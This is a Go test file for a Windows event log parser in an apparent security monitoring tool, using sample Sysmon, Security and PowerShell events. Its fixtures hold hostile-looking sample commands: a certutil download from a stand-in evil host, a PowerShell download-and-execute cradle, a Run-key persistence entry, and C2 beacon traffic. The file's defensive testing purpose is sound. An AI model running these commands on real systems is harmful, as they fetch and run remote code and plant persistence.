package collectors

import (
	"path/filepath"
	"testing"
)

func TestParseWindowsEventXML_SysmonAndNative(t *testing.T) {
	tests := []struct {
		name     string
		xml      string
		wantChan string
		wantRec  uint64
		check    func(t *testing.T, item interface{})
	}{
		{
			name: "Sysmon Event 1 ProcessCreate",
			xml: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <EventID>1</EventID>
    <EventRecordID>101</EventRecordID>
    <Channel>Microsoft-Windows-Sysmon/Operational</Channel>
  </System>
  <EventData>
    <Data Name="ProcessId">4242</Data>
    <Data Name="Image">C:\Windows\System32\cmd.exe</Data>
    <Data Name="CommandLine">cmd.exe /c whoami</Data>
    <Data Name="User">CORP\alice</Data>
    <Data Name="ParentProcessId">1111</Data>
    <Data Name="ParentImage">C:\Windows\explorer.exe</Data>
    <Data Name="Hashes">MD5=ABCD,SHA256=E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-Sysmon/Operational",
			wantRec:  101,
			check: func(t *testing.T, item interface{}) {
				p, ok := item.(*ProcessData)
				if !ok {
					t.Fatalf("got %T, want *ProcessData", item)
				}
				if p.ID != 4242 || p.Name != "cmd.exe" || p.ParentID != 1111 {
					t.Fatalf("unexpected process data: %+v", p)
				}
				if p.Hash != "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" {
					t.Fatalf("unexpected hash: %q", p.Hash)
				}
			},
		},
		{
			name: "Sysmon Event 3 NetworkConnect",
			xml: `<Event>
  <System><EventID>3</EventID><EventRecordID>102</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
  <EventData>
    <Data Name="ProcessId">500</Data>
    <Data Name="Image">C:\Temp\beacon.exe</Data>
    <Data Name="Protocol">tcp</Data>
    <Data Name="SourceIp">10.0.0.5</Data>
    <Data Name="SourcePort">51234</Data>
    <Data Name="DestinationIp">203.0.113.10</Data>
    <Data Name="DestinationPort">4444</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-Sysmon/Operational",
			wantRec:  102,
			check: func(t *testing.T, item interface{}) {
				n, ok := item.(*NetworkData)
				if !ok {
					t.Fatalf("got %T, want *NetworkData", item)
				}
				if n.RemoteAddress != "203.0.113.10" || n.RemotePort != 4444 || n.ProcessName != "beacon.exe" {
					t.Fatalf("unexpected network data: %+v", n)
				}
			},
		},
		{
			name: "Sysmon Event 11 FileCreate",
			xml: `<Event>
  <System><EventID>11</EventID><EventRecordID>103</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
  <EventData>
    <Data Name="TargetFilename">C:\Users\bob\Downloads\payload.exe</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-Sysmon/Operational",
			wantRec:  103,
			check: func(t *testing.T, item interface{}) {
				h, ok := item.(*HashData)
				if !ok {
					t.Fatalf("got %T, want *HashData", item)
				}
				if h.FilePath != `C:\Users\bob\Downloads\payload.exe` {
					t.Fatalf("unexpected file path: %q", h.FilePath)
				}
			},
		},
		{
			name: "Sysmon Event 13 RegistryEvent",
			xml: `<Event>
  <System><EventID>13</EventID><EventRecordID>104</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
  <EventData>
    <Data Name="EventType">SetValue</Data>
    <Data Name="TargetObject">HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Evil</Data>
    <Data Name="Details">C:\Temp\evil.exe</Data>
    <Data Name="ProcessId">777</Data>
    <Data Name="Image">C:\Windows\System32\reg.exe</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-Sysmon/Operational",
			wantRec:  104,
			check: func(t *testing.T, item interface{}) {
				r, ok := item.(*RegistryData)
				if !ok {
					t.Fatalf("got %T, want *RegistryData", item)
				}
				if r.Severity != "high" || r.Operation != "setvalue" || r.ProcessName != "reg.exe" {
					t.Fatalf("unexpected registry data: %+v", r)
				}
			},
		},
		{
			name: "Sysmon Event 22 DNSQuery",
			xml: `<Event>
  <System><EventID>22</EventID><EventRecordID>105</EventRecordID><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
  <EventData>
    <Data Name="ProcessId">888</Data>
    <Data Name="Image">C:\Windows\System32\curl.exe</Data>
    <Data Name="QueryName">c2.evil.example.</Data>
    <Data Name="QueryResults">::ffff:198.51.100.2;</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-Sysmon/Operational",
			wantRec:  105,
			check: func(t *testing.T, item interface{}) {
				d, ok := item.(*DNSQueryData)
				if !ok {
					t.Fatalf("got %T, want *DNSQueryData", item)
				}
				if d.QueryName != "c2.evil.example" || d.PID != 888 {
					t.Fatalf("unexpected dns data: %+v", d)
				}
			},
		},
		{
			name: "Security 4688 Process Creation",
			xml: `<Event>
  <System><EventID>4688</EventID><EventRecordID>550</EventRecordID><Channel>Security</Channel></System>
  <EventData>
    <Data Name="NewProcessId">0x100</Data>
    <Data Name="ProcessId">0x20</Data>
    <Data Name="NewProcessName">C:\Windows\System32\certutil.exe</Data>
    <Data Name="CommandLine">certutil -urlcache -f http://evil/a.exe</Data>
    <Data Name="ParentProcessName">C:\Windows\System32\cmd.exe</Data>
    <Data Name="SubjectUserName">bob</Data>
    <Data Name="SubjectDomainName">CORP</Data>
  </EventData>
</Event>`,
			wantChan: "Security",
			wantRec:  550,
			check: func(t *testing.T, item interface{}) {
				p, ok := item.(*ProcessData)
				if !ok {
					t.Fatalf("got %T, want *ProcessData", item)
				}
				if p.ID != 256 || p.PPID != 32 || p.Username != `CORP\bob` {
					t.Fatalf("unexpected 4688 process: %+v", p)
				}
			},
		},
		{
			name: "PowerShell 4104 ScriptBlock",
			xml: `<Event>
  <System><EventID>4104</EventID><EventRecordID>900</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel></System>
  <EventData>
    <Data Name="ScriptBlockText">Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')</Data>
  </EventData>
</Event>`,
			wantChan: "Microsoft-Windows-PowerShell/Operational",
			wantRec:  900,
			check: func(t *testing.T, item interface{}) {
				p, ok := item.(*ProcessData)
				if !ok {
					t.Fatalf("got %T, want *ProcessData", item)
				}
				if p.Name != "powershell_scriptblock" || p.CommandLine == "" {
					t.Fatalf("unexpected 4104 scriptblock: %+v", p)
				}
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ch, rec, item, ok := ParseWindowsEventXML(tt.xml)
			if !ok {
				t.Fatalf("ParseWindowsEventXML returned ok=false")
			}
			if ch != tt.wantChan || rec != tt.wantRec {
				t.Fatalf("got (%q, %d), want (%q, %d)", ch, rec, tt.wantChan, tt.wantRec)
			}
			tt.check(t, item)
		})
	}
}

func TestBookmarkStore_PersistAndReload(t *testing.T) {
	path := filepath.Join(t.TempDir(), "winlog_bookmarks.json")
	store := NewBookmarkStore(path)
	store.Set("Security", 42)
	store.Set("Security", 15) // older ID must not overwrite newer
	store.Set("Microsoft-Windows-Sysmon/Operational", 99)
	if err := store.Save(); err != nil {
		t.Fatalf("Save() failed: %v", err)
	}

	reloaded := NewBookmarkStore(path)
	if got := reloaded.Get("Security"); got != 42 {
		t.Fatalf("Security bookmark = %d, want 42", got)
	}
	if got := reloaded.Get("Microsoft-Windows-Sysmon/Operational"); got != 99 {
		t.Fatalf("Sysmon bookmark = %d, want 99", got)
	}
}
